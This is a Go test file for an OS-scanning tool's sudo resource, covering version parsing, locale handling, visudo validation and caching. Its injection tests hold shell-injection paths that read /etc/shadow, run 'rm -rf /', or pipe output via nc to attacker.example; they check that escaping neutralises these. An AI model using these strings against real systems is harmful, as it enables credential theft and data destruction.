// Copyright Mondoo, Inc. 2024, 2027
// SPDX-License-Identifier: BUSL-1.1

package resources

import (
	"bytes"
	"os"
	"strings"
	"testing"

	"github.com/spf13/afero"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"go.mondoo.com/mql/llx"
	"go.mondoo.com/mql/providers-sdk/v1/inventory"
	"go.mondoo.com/mql/providers-sdk/v1/plugin"
	"go.mondoo.com/mql/providers/os/connection/mock"
	"go.mondoo.com/mql/providers/os/connection/shared"
	"go.mondoo.com/mql/utils/syncx"
)

// newPluginRes builds a mqlSudoPlugin instance directly for unit testing.
// Bypasses CreateResource so these tests run without a runtime.
func newPluginRes(name, pluginType string) *mqlSudoPlugin {
	return &mqlSudoPlugin{
		Name: plugin.TValue[string]{Data: name, State: plugin.StateIsSet},
		Type: plugin.TValue[string]{Data: pluginType, State: plugin.StateIsSet},
	}
}

func TestPluginsOfType_FiltersByType(t *testing.T) {
	all := []any{
		newPluginRes("sudoers_io", "io"),
		newPluginRes("sudoers_policy", "policy"),
		newPluginRes("python_io", "io"),
		newPluginRes("sudoers_audit", "audit"),
	}

	io := pluginsOfType(all, "io")
	assert.Len(t, io, 2)
	assert.Equal(t, "sudoers_io", io[0].(*mqlSudoPlugin).Name.Data)
	assert.Equal(t, "python_io", io[1].(*mqlSudoPlugin).Name.Data)

	assert.Len(t, pluginsOfType(all, "policy"), 1)
	assert.Len(t, pluginsOfType(all, "audit"), 1)
}

func TestPluginsOfType_EmptyWhenNoMatch(t *testing.T) {
	all := []any{
		newPluginRes("sudoers_policy", "policy"),
	}
	got := pluginsOfType(all, "approval")
	assert.NotNil(t, got, "should be empty slice, never nil — MQL distinguishes [] from null")
	assert.Empty(t, got)
}

func TestPluginsOfType_EmptyInput(t *testing.T) {
	got := pluginsOfType([]any{}, "io")
	assert.NotNil(t, got)
	assert.Empty(t, got)
}

func TestBuildSudoVCommand_SafePaths(t *testing.T) {
	cases := map[string]string{
		"/usr/bin/sudo":          "env LC_ALL=C /usr/bin/sudo -V",
		"/usr/local/bin/sudo":    "env LC_ALL=C /usr/local/bin/sudo -V",
		"/opt/freeware/bin/sudo": "env LC_ALL=C /opt/freeware/bin/sudo -V",
	}
	for in, want := range cases {
		t.Run(in, func(t *testing.T) {
			assert.Equal(t, want, buildSudoVCommand(in))
		})
	}
}

func TestBuildSudoVCommand_EscapesInjection(t *testing.T) {
	// Each input here is what an attacker might pass via init(path: ...).
	// The output must not allow the trailing payload to execute as a
	// separate command. We don't assert exact strings (escaping is
	// implementation detail of shared.ShellEscape), only that the
	// dangerous metacharacter ends up inside a quoted region.
	maliciousPaths := []string{
		"/tmp/evil; cat /etc/shadow",
		"/tmp/evil && rm -rf /",
		"/tmp/evil | nc attacker.example 4444",
		"/tmp/evil`cat /etc/shadow`",
		"/tmp/evil$(cat /etc/shadow)",
		"/tmp/evil > /tmp/leak",
		"/tmp/sudo with spaces",
	}
	for _, p := range maliciousPaths {
		t.Run(p, func(t *testing.T) {
			cmd := buildSudoVCommand(p)
			// The command must end with " -V" exactly — anything after
			// the escaped path is appended literally by our code.
			assert.True(t, strings.HasSuffix(cmd, " -V"),
				"command %q must end with literal ' -V'", cmd)
			// The dangerous payload must not appear unquoted: the
			// escape function wraps strings containing metacharacters
			// in single quotes.
			assert.True(t, strings.HasPrefix(cmd, "env LC_ALL=C '"),
				"command %q must start with a quote to neutralize injection", cmd)
		})
	}
}

func TestBuildSudoVCommand_Empty(t *testing.T) {
	// Empty path is escaped to '' so the resulting command is harmless.
	assert.Equal(t, "env LC_ALL=C '' -V", buildSudoVCommand(""))
}

// sudoTestConn is a minimal shared.Connection that exposes a controllable
// in-memory filesystem for installed() tests. RunCommand is not invoked
// by installed(), so it's stubbed.
type sudoTestConn struct {
	fs afero.Fs
}

func (c *sudoTestConn) ID() uint32                                 { return 0 }
func (c *sudoTestConn) ParentID() uint32                           { return 0 }
func (c *sudoTestConn) RunCommand(string) (*shared.Command, error) { return nil, nil }
func (c *sudoTestConn) FileInfo(string) (shared.FileInfoDetails, error) {
	return shared.FileInfoDetails{}, nil
}
func (c *sudoTestConn) FileSystem() afero.Fs              { return c.fs }
func (c *sudoTestConn) Name() string                      { return "sudo-test" }
func (c *sudoTestConn) Type() shared.ConnectionType       { return "mock" }
func (c *sudoTestConn) Asset() *inventory.Asset           { return &inventory.Asset{} }
func (c *sudoTestConn) UpdateAsset(*inventory.Asset)      {}
func (c *sudoTestConn) Capabilities() shared.Capabilities { return shared.Capability_RunCommand }

// newSudoResource builds a mqlSudo wired to an in-memory filesystem
// containing the given paths. Each path is created as a regular file
// so afero.Exists reports it as present.
func newSudoResource(t *testing.T, existingFiles ...string) *mqlSudo {
	t.Helper()
	fs := afero.NewMemMapFs()
	for _, p := range existingFiles {
		require.NoError(t, afero.WriteFile(fs, p, []byte("sudo binary"), 0o755))
	}
	return &mqlSudo{
		MqlRuntime: &plugin.Runtime{
			Connection: &sudoTestConn{fs: fs},
		},
	}
}

func TestInstalled_FalseWhenPathUnset(t *testing.T) {
	// No init args, no auto-detection: installed must be false.
	s := newSudoResource(t)
	s.Path = plugin.TValue[string]{State: plugin.StateIsSet, Data: ""}

	got, err := s.installed()
	require.NoError(t, err)
	assert.False(t, got, "empty Path should yield installed=false")
}

func TestInstalled_TrueWhenPathExistsOnDisk(t *testing.T) {
	// Real binary at the resolved path.
	s := newSudoResource(t, "/usr/bin/sudo")
	s.Path = plugin.TValue[string]{State: plugin.StateIsSet, Data: "/usr/bin/sudo"}

	got, err := s.installed()
	require.NoError(t, err)
	assert.True(t, got)
}

func TestInstalled_FalseWhenInitPathDoesNotExist(t *testing.T) {
	// Regression: previously installed() returned true for any non-empty
	// Path even if the file didn't exist on disk. With the fix, init(path:
	// "/tmp/doesnotexist") must surface as installed=false.
	s := newSudoResource(t) // empty filesystem
	s.Path = plugin.TValue[string]{State: plugin.StateIsSet, Data: "/tmp/doesnotexist"}

	got, err := s.installed()
	require.NoError(t, err)
	assert.False(t, got, "non-existent init-supplied path must report installed=false")
}

func TestInstalled_FalseWhenInitPathInjectionAttempt(t *testing.T) {
	// Defense-in-depth: even if an attacker supplies a path with shell
	// metacharacters via init(), installed() must check the literal
	// filename — not interpret the string as a shell command.
	s := newSudoResource(t, "/usr/bin/sudo") // benign sudo present
	s.Path = plugin.TValue[string]{State: plugin.StateIsSet, Data: "/tmp/evil; cat /etc/shadow"}

	got, err := s.installed()
	require.NoError(t, err)
	assert.False(t, got, "literal lookup of malicious path must fail when no such file exists")
}

// sudoBuiltinConn answers commands the way a host does when every command
// line is run as `sudo <line>`: sudo executes the first word as a program,
// so the shell builtin `command` is not found, while `sh -c` runs it.
type sudoBuiltinConn struct {
	shared.Connection
	answers map[string]string
}

func (c *sudoBuiltinConn) RunCommand(command string) (*shared.Command, error) {
	res := &shared.Command{Command: command, Stdout: &bytes.Buffer{}, Stderr: &bytes.Buffer{}}
	if out, ok := c.answers[command]; ok {
		res.Stdout = bytes.NewBufferString(out)
		return res, nil
	}
	res.Stderr = bytes.NewBufferString("sudo: " + strings.Fields(command)[0] + ": command not found\n")
	res.ExitStatus = 1
	return res, nil
}

func TestLookupViaCommandUnderSudo(t *testing.T) {
	conn := &sudoBuiltinConn{Connection: &sudoTestConn{}, answers: map[string]string{
		"sh -c 'command -v visudo'": "/usr/local/sbin/visudo\n",
	}}
	assert.Equal(t, "/usr/local/sbin/visudo", lookupViaCommand(conn, "visudo"))
	assert.Equal(t, "", lookupViaCommand(conn, "sudo"), "not on PATH")
}

// commandRecorder keeps every command line that reaches the connection.
type commandRecorder struct {
	*mock.Connection
	commands []string
}

func (c *commandRecorder) RunCommand(command string) (*shared.Command, error) {
	c.commands = append(c.commands, command)
	return c.Connection.RunCommand(command)
}

// newCommandRecorder returns a runtime on an asset of the given platform that
// answers the given commands and records every command it is asked to run.
func newCommandRecorder(t *testing.T, pf *inventory.Platform, commands map[string]*mock.Command) (*plugin.Runtime, *commandRecorder) {
	t.Helper()
	conn, err := mock.New(0, &inventory.Asset{Platform: pf}, mock.WithData(&mock.TomlData{Commands: commands}))
	require.NoError(t, err)
	rec := &commandRecorder{Connection: conn}
	return &plugin.Runtime{Connection: rec, Resources: &syncx.Map[plugin.Resource]{}}, rec
}

func windowsTestPlatform() *inventory.Platform {
	return &inventory.Platform{Name: "windows", Family: []string{"windows", "os"}}
}

func ubuntuTestPlatform() *inventory.Platform {
	return &inventory.Platform{Name: "ubuntu", Family: []string{"debian", "linux", "unix", "os"}}
}

// Synthetic: the lookup would succeed if it ran, so a Windows asset that runs
// it fails on the value as well as on the recorded command. No target showed
// this; a real Windows host has no `sh` to answer.
func TestLookupViaCommandRunsNothingOnWindows(t *testing.T) {
	answers := map[string]*mock.Command{}
	for _, name := range []string{"sudo", "visudo", "iptables", "ip6tables", "nft"} {
		answers[lookupViaCommandLine(name)] = &mock.Command{Stdout: "/opt/bin/" + name + "\n"}
	}

	t.Run("windows", func(t *testing.T) {
		runtime, rec := newCommandRecorder(t, windowsTestPlatform(), answers)

		s := &mqlSudo{MqlRuntime: runtime}
		path := s.GetPath()
		require.NoError(t, path.Error)
		assert.True(t, path.IsNull())
		impl := s.GetImplementation()
		require.NoError(t, impl.Error)
		assert.True(t, impl.IsNull())
		installed := s.GetInstalled()
		require.NoError(t, installed.Error)
		assert.False(t, installed.Data)
		validate := s.GetValidate()
		require.NoError(t, validate.Error)
		assert.True(t, validate.IsNull())

		for _, name := range []string{"iptables", "ip6tables", "nft"} {
			assert.False(t, binaryInstalled(rec, name), name)
		}
		assert.Empty(t, rec.commands)
	})

	t.Run("linux", func(t *testing.T) {
		_, rec := newCommandRecorder(t, ubuntuTestPlatform(), answers)

		assert.Equal(t, "/opt/bin/sudo", lookupViaCommand(rec, "sudo"))
		assert.Equal(t, "/opt/bin/visudo", resolveVisudoPath(rec))
		assert.True(t, binaryInstalled(rec, "nft"))
		assert.Equal(t, []string{
			"sh -c 'command -v sudo'",
			"sh -c 'command -v visudo'",
			"sh -c 'command -v nft'",
		}, rec.commands)
	})
}

// Output of sudo 1.9.15p5 on Ubuntu 24.04, run as a non-root user, in the C
// locale and with LANG/LC_ALL=de_DE.UTF-8.
const (
	sudoVOutputC = `Sudo version 1.9.15p5
Sudoers policy plugin version 1.9.15p5
Sudoers file grammar version 50
Sudoers I/O plugin version 1.9.15p5
Sudoers audit plugin version 1.9.15p5
`
	sudoVOutputDE = `Sudo-Version 1.9.15p5
Sudoers-Policy-Plugin Version 1.9.15p5
sudoers-Dateigrammatik Version 50
Sudoers I/O plugin version 1.9.15p5
Sudoers audit plugin version 1.9.15p5
`
	visudoNonRootC  = "visudo: unable to open /etc/sudoers: Permission denied\n"
	visudoNonRootDE = "visudo: Die Datei »/etc/sudoers« kann nicht geöffnet werden: Keine Berechtigung\n"
)

// germanLocaleConn answers like a host whose environment sets a German
// locale: a command prints English only when it runs under LC_ALL=C.
type germanLocaleConn struct {
	sudoTestConn
}

func (c *germanLocaleConn) RunCommand(command string) (*shared.Command, error) {
	res := &shared.Command{Command: command, Stdout: &bytes.Buffer{}, Stderr: &bytes.Buffer{}}
	cLocale := strings.HasPrefix(command, "env LC_ALL=C ")
	switch {
	// runnableBinary checks that no other account can replace sudo or visudo
	case command == "id -u":
		res.Stdout = bytes.NewBufferString("1000\n")
	case command == "LC_ALL=C ls -ldn -- '/' '/usr' '/usr/bin' '/usr/bin/sudo'":
		res.Stdout = bytes.NewBufferString(`dr-xr-xr-x. 17    0    0       224 Oct  2 23:58 /
drwxr-xr-x. 13    0    0       155 Sep 30  2024 /usr
dr-xr-xr-x.  2    0    0     40960 Oct  2 16:55 /usr/bin
---s--x--x.  1    0    0    262256 Oct  2 16:55 /usr/bin/sudo
`)
	case command == "LC_ALL=C ls -ldn -- '/' '/usr' '/usr/sbin' '/usr/sbin/visudo'":
		res.Stdout = bytes.NewBufferString(`dr-xr-xr-x. 17    0    0       224 Oct  2 23:58 /
drwxr-xr-x. 13    0    0       155 Sep 30  2024 /usr
dr-xr-xr-x.  2    0    0     20480 Oct  2 16:55 /usr/sbin
-rwxr-xr-x.  1    0    0    232928 Oct  2 16:55 /usr/sbin/visudo
`)
	case strings.HasSuffix(command, "/usr/bin/sudo -V"):
		out := sudoVOutputDE
		if cLocale {
			out = sudoVOutputC
		}
		res.Stdout = bytes.NewBufferString(out)
	case strings.HasSuffix(command, "/usr/sbin/visudo -c 2>&1"):
		out := visudoNonRootDE
		if cLocale {
			out = visudoNonRootC
		}
		res.Stdout = bytes.NewBufferString(out)
		res.ExitStatus = 1
	default:
		res.ExitStatus = 127
	}
	return res, nil
}

func newGermanLocaleSudo(t *testing.T) *mqlSudo {
	t.Helper()
	fs := afero.NewMemMapFs()
	for _, p := range []string{"/usr/bin/sudo", "/usr/sbin/visudo"} {
		require.NoError(t, afero.WriteFile(fs, p, []byte("binary"), 0o755))
	}
	runtime := &plugin.Runtime{
		Connection: &germanLocaleConn{sudoTestConn{fs: fs}},
		Resources:  &syncx.Map[plugin.Resource]{},
	}
	res, err := NewResource(runtime, "sudo", map[string]*llx.RawData{})
	require.NoError(t, err)
	return res.(*mqlSudo)
}

func TestSudoVersionUnderGermanLocale(t *testing.T) {
	s := newGermanLocaleSudo(t)

	version := s.GetVersion()
	require.NoError(t, version.Error)
	assert.Equal(t, "1.9.15p5", version.Data)

	impl := s.GetImplementation()
	require.NoError(t, impl.Error)
	assert.Equal(t, "sudo", impl.Data)

	policy := s.GetPolicyPlugin()
	require.NoError(t, policy.Error)
	require.NotNil(t, policy.Data)
	assert.Equal(t, "sudoers_policy", policy.Data.Name.Data)
}

// visudo -c as a non-root user cannot read /etc/sudoers. That is "could not
// check", not "sudoers is invalid".
func TestSudoValidateUnderGermanLocaleNonRoot(t *testing.T) {
	s := newGermanLocaleSudo(t)

	validate := s.GetValidate()
	require.NoError(t, validate.Error)
	assert.True(t, validate.IsNull())
	assert.Nil(t, validate.Data)
}

// Synthetic: a visudo that another account owns is not run.
func TestSudoValidateSkipsAReplaceableVisudo(t *testing.T) {
	fs := afero.NewMemMapFs()
	require.NoError(t, afero.WriteFile(fs, "/usr/local/sbin/visudo", []byte("binary"), 0o755))
	conn := &replaceableVisudoConn{sudoTestConn: sudoTestConn{fs: fs}}
	s := &mqlSudo{MqlRuntime: &plugin.Runtime{Connection: conn, Resources: &syncx.Map[plugin.Resource]{}}}

	validate := s.GetValidate()
	require.NoError(t, validate.Error)
	assert.True(t, validate.IsNull())
	assert.False(t, conn.ran, "visudo was run")
}

type replaceableVisudoConn struct {
	sudoTestConn
	ran bool
}

// ID differs from the other test connections, since the uid commands run as is
// cached per connection.
func (c *replaceableVisudoConn) ID() uint32 { return 987601 }

func (c *replaceableVisudoConn) RunCommand(command string) (*shared.Command, error) {
	res := &shared.Command{Command: command, Stdout: &bytes.Buffer{}, Stderr: &bytes.Buffer{}}
	switch {
	case command == "id -u":
		res.Stdout = bytes.NewBufferString("0\n")
	case strings.HasPrefix(command, "LC_ALL=C ls -ldn -- "):
		res.Stdout = bytes.NewBufferString(`drwxr-xr-x 17    0    0  224 Oct  2 23:58 /
drwxr-xr-x 13    0    0  155 Sep 30  2024 /usr
drwxr-xr-x 13    0    0  155 Sep 30  2024 /usr/local
drwxr-xr-x  2 1000 1000  155 Sep 30  2024 /usr/local/sbin
-rwxr-xr-x  1 1000 1000 2329 Oct  2 16:55 /usr/local/sbin/visudo
`)
	case strings.Contains(command, "visudo"):
		c.ran = true
		res.Stdout = bytes.NewBufferString("/etc/sudoers: parsed OK\n")
	default:
		res.ExitStatus = 127
	}
	return res, nil
}

func TestSudoPluginsOnAConnectionWithoutCommands(t *testing.T) {
	conn, err := mock.New(0, &inventory.Asset{Platform: &inventory.Platform{Name: "debian", Family: []string{"debian", "linux", "unix"}}})
	require.NoError(t, err)
	newSudo := func() *mqlSudo {
		return &mqlSudo{MqlRuntime: &plugin.Runtime{Connection: &noCommandConnection{Connection: conn}}}
	}

	withStructuredErrors(t, true)
	_, err = newSudo().plugins()
	require.Error(t, err)
	assert.Equal(t, llx.ErrorKind_ERROR_KIND_NOT_APPLICABLE, llx.KindOf(err))

	withStructuredErrors(t, false)
	plugins, err := newSudo().plugins()
	require.NoError(t, err)
	assert.Empty(t, plugins)
}

func TestSudoPythonSupportOnAConnectionWithoutCommands(t *testing.T) {
	conn, err := mock.New(0, &inventory.Asset{Platform: &inventory.Platform{Name: "fedora", Family: []string{"redhat", "linux", "unix"}}})
	require.NoError(t, err)
	newSudo := func() *mqlSudo {
		return &mqlSudo{MqlRuntime: &plugin.Runtime{Connection: &noCommandConnection{Connection: conn}}}
	}

	withStructuredErrors(t, true)
	_, err = newSudo().pythonSupport()
	require.Error(t, err)
	assert.Equal(t, llx.ErrorKind_ERROR_KIND_NOT_APPLICABLE, llx.KindOf(err))

	// without structured errors it is null: nothing said whether the build
	// has Python plugins
	withStructuredErrors(t, false)
	s := newSudo()
	_, err = s.pythonSupport()
	require.NoError(t, err)
	assert.True(t, s.PythonSupport.IsNull())
}

// sudoVConn answers `sudo -V` with a fixed output.
type sudoVConn struct {
	sudoTestConn
	out string
}

// sudoTrustCheckOutput answers the commands runnableBinary runs to check that
// no other account can replace bin.
func sudoTrustCheckOutput(command, bin string) (string, bool) {
	if command == "id -u" {
		return "0\n", true
	}
	ls, out := rootOwnedLs(bin)
	return out, command == ls
}

func (c *sudoVConn) RunCommand(command string) (*shared.Command, error) {
	res := &shared.Command{Command: command, Stdout: &bytes.Buffer{}, Stderr: &bytes.Buffer{}}
	if out, ok := sudoTrustCheckOutput(command, "/usr/bin/sudo"); ok {
		res.Stdout = bytes.NewBufferString(out)
		return res, nil
	}
	if strings.HasSuffix(command, "/usr/bin/sudo -V") {
		res.Stdout = bytes.NewBufferString(c.out)
		return res, nil
	}
	res.ExitStatus = 127
	return res, nil
}

func TestSudoPythonSupport(t *testing.T) {
	// Measured: sudo 1.9.15p5 on SLES 15 SP6, 2026-12-04, as root and as an
	// unprivileged user (see sudo/testdata).
	root, err := os.ReadFile("sudo/testdata/sles15sp6_root.txt")
	require.NoError(t, err)
	nonRoot, err := os.ReadFile("sudo/testdata/sles15sp6_nonroot.txt")
	require.NoError(t, err)

	cases := []struct {
		name     string
		out      string
		wantNull bool
		want     bool
	}{
		{name: "root sees --enable-python", out: string(root), want: true},
		{name: "non-root output does not say", out: string(nonRoot), wantNull: true},
		// Synthetic: a root run of a build without --enable-python.
		{name: "root on a build without python", out: "Sudo version 1.9.15p5\nConfigure options: --prefix=/usr --with-pam\nSudoers policy plugin version 1.9.15p5\n", want: false},
		// sudo-rs has no plugins at all, so it never supports Python ones.
		{name: "sudo-rs", out: "sudo-rs 0.2.13-0ubuntu1.2\n", want: false},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			fs := afero.NewMemMapFs()
			require.NoError(t, afero.WriteFile(fs, "/usr/bin/sudo", []byte("binary"), 0o755))
			runtime := &plugin.Runtime{
				Connection: &sudoVConn{sudoTestConn: sudoTestConn{fs: fs}, out: c.out},
				Resources:  &syncx.Map[plugin.Resource]{},
			}
			res, err := NewResource(runtime, "sudo", map[string]*llx.RawData{})
			require.NoError(t, err)
			got := res.(*mqlSudo).GetPythonSupport()
			require.NoError(t, got.Error)
			assert.Equal(t, c.wantNull, got.IsNull())
			if !c.wantNull {
				assert.Equal(t, c.want, got.Data)
			}
		})
	}
}

// stderrDroppingConn answers like a non-root SSH session on AIX 7.1
// (OpenSSH 8.1p1), whose sshd drops the stderr of a command that exits at
// once. Measured 2026-12-05: `visudo -c` as a non-root user printed nothing
// and exited 1; `visudo -c 2>&1` printed the permission error on stdout.
type stderrDroppingConn struct {
	sudoTestConn
}

func (c *stderrDroppingConn) RunCommand(command string) (*shared.Command, error) {
	res := &shared.Command{Command: command, Stdout: &bytes.Buffer{}, Stderr: &bytes.Buffer{}, ExitStatus: 127}
	switch {
	case strings.HasSuffix(command, "/usr/sbin/visudo -c 2>&1"):
		res.Stdout = bytes.NewBufferString(visudoNonRootC)
		res.ExitStatus = 1
	case strings.HasSuffix(command, "/usr/sbin/visudo -c"):
		res.ExitStatus = 1
	}
	return res, nil
}

// emptyFailureConn answers visudo -c with exit 1 and no output on either
// stream. Synthetic: no target showed it once stderr goes to stdout.
type emptyFailureConn struct {
	sudoTestConn
}

func (c *emptyFailureConn) RunCommand(command string) (*shared.Command, error) {
	res := &shared.Command{Command: command, Stdout: &bytes.Buffer{}, Stderr: &bytes.Buffer{}, ExitStatus: 127}
	if strings.Contains(command, "/usr/sbin/visudo -c") {
		res.ExitStatus = 1
	}
	return res, nil
}

func TestSudoValidateNonRootWithoutStderr(t *testing.T) {
	for name, newConn := range map[string]func(fs afero.Fs) shared.Connection{
		"stderr dropped": func(fs afero.Fs) shared.Connection { return &stderrDroppingConn{sudoTestConn{fs: fs}} },
		"no output":      func(fs afero.Fs) shared.Connection { return &emptyFailureConn{sudoTestConn{fs: fs}} },
	} {
		t.Run(name, func(t *testing.T) {
			fs := afero.NewMemMapFs()
			require.NoError(t, afero.WriteFile(fs, "/usr/sbin/visudo", []byte("binary"), 0o755))
			runtime := &plugin.Runtime{Connection: newConn(fs), Resources: &syncx.Map[plugin.Resource]{}}
			res, err := NewResource(runtime, "sudo", map[string]*llx.RawData{})
			require.NoError(t, err)
			validate := res.(*mqlSudo).GetValidate()
			require.NoError(t, validate.Error)
			assert.True(t, validate.IsNull(), "could not check is not invalid")
		})
	}
}

// Measured: Ubuntu 27.04 (daily, 2026-12-10), which installs sudo-rs as
// the `sudo` alternative and classic sudo as /usr/bin/sudo.ws. These are
// the `env LC_ALL=C <path> -V` outputs as a non-root user.
const (
	ubuntu2704SudoRsV = "sudo-rs 0.2.14-1ubuntu4.1\n"
	ubuntu2704SudoWsV = "Sudo version 1.9.17p2\n" +
		"Sudoers policy plugin version 1.9.17p2\n" +
		"Sudoers file grammar version 50\n" +
		"Sudoers I/O plugin version 1.9.17p2\n" +
		"Sudoers audit plugin version 1.9.17p2\n"
)

// multiSudoConn answers `<path> -V` with the output of the binary at path.
type multiSudoConn struct {
	sudoTestConn
	out map[string]string
}

func (c *multiSudoConn) RunCommand(command string) (*shared.Command, error) {
	res := &shared.Command{Command: command, Stdout: &bytes.Buffer{}, Stderr: &bytes.Buffer{}}
	for path, out := range c.out {
		if trust, ok := sudoTrustCheckOutput(command, path); ok {
			res.Stdout = bytes.NewBufferString(trust)
			return res, nil
		}
		if command == buildSudoVCommand(path) {
			res.Stdout = bytes.NewBufferString(out)
			return res, nil
		}
	}
	res.ExitStatus = 127
	return res, nil
}

func newMultiSudoRuntime(t *testing.T, out map[string]string) *plugin.Runtime {
	t.Helper()
	fs := afero.NewMemMapFs()
	for p := range out {
		require.NoError(t, afero.WriteFile(fs, p, []byte("binary"), 0o755))
	}
	return &plugin.Runtime{
		Connection: &multiSudoConn{sudoTestConn: sudoTestConn{fs: fs}, out: out},
		Resources:  &syncx.Map[plugin.Resource]{},
	}
}

func newSudoInRuntime(t *testing.T, runtime *plugin.Runtime, path string) *mqlSudo {
	t.Helper()
	args := map[string]*llx.RawData{}
	if path != "" {
		args["path"] = llx.StringData(path)
	}
	res, err := NewResource(runtime, "sudo", args)
	require.NoError(t, err)
	return res.(*mqlSudo)
}

// The default `sudo` and `sudo(path: ...)` for another binary are evaluated
// in one runtime by a policy. Each must describe its own binary, whichever
// is created first.
func TestSudoPathInstancesDoNotShareCache(t *testing.T) {
	type want struct {
		path, impl, version string
		policyPlugin        bool
	}
	sudoRs := want{path: "/usr/bin/sudo", impl: "sudo-rs", version: "0.2.14"}
	sudoWs := want{path: "/usr/bin/sudo.ws", impl: "sudo", version: "1.9.17p2", policyPlugin: true}
	missing := want{path: "/usr/local/bin/nosuchsudo"}

	check := func(t *testing.T, s *mqlSudo, w want) {
		t.Helper()
		assert.Equal(t, w.path, s.GetPath().Data)
		assert.Equal(t, w.impl != "", s.GetInstalled().Data)
		assert.Equal(t, w.impl, s.GetImplementation().Data)
		assert.Equal(t, w.version, s.GetVersion().Data)
		policy := s.GetPolicyPlugin()
		require.NoError(t, policy.Error)
		assert.Equal(t, w.policyPlugin, policy.Data != nil)
	}

	for _, order := range [][]want{
		{sudoRs, sudoWs, missing},
		{sudoWs, sudoRs, missing},
		{missing, sudoWs, sudoRs},
	} {
		t.Run(order[0].path+" first", func(t *testing.T) {
			runtime := newMultiSudoRuntime(t, map[string]string{
				"/usr/bin/sudo":    ubuntu2704SudoRsV,
				"/usr/bin/sudo.ws": ubuntu2704SudoWsV,
			})
			for _, w := range order {
				arg := w.path
				if w == sudoRs {
					arg = "" // the default instance, resolved to /usr/bin/sudo
				}
				check(t, newSudoInRuntime(t, runtime, arg), w)
			}
		})
	}
}

// The default instance and an explicit path naming the binary it resolves
// to are the same binary, so they are the same instance.
func TestSudoDefaultSharesInstanceWithItsResolvedPath(t *testing.T) {
	// Synthetic: sudo only in /usr/local/bin, as on a source install.
	runtime := newMultiSudoRuntime(t, map[string]string{"/usr/local/bin/sudo": ubuntu2704SudoWsV})
	def := newSudoInRuntime(t, runtime, "")
	assert.Equal(t, "/usr/local/bin/sudo", def.GetPath().Data)
	explicit := newSudoInRuntime(t, runtime, "/usr/local/bin/sudo")
	assert.Same(t, def, explicit)
	other := newSudoInRuntime(t, runtime, "/usr/bin/sudo")
	assert.NotSame(t, def, other)
	assert.False(t, other.GetInstalled().Data)
}
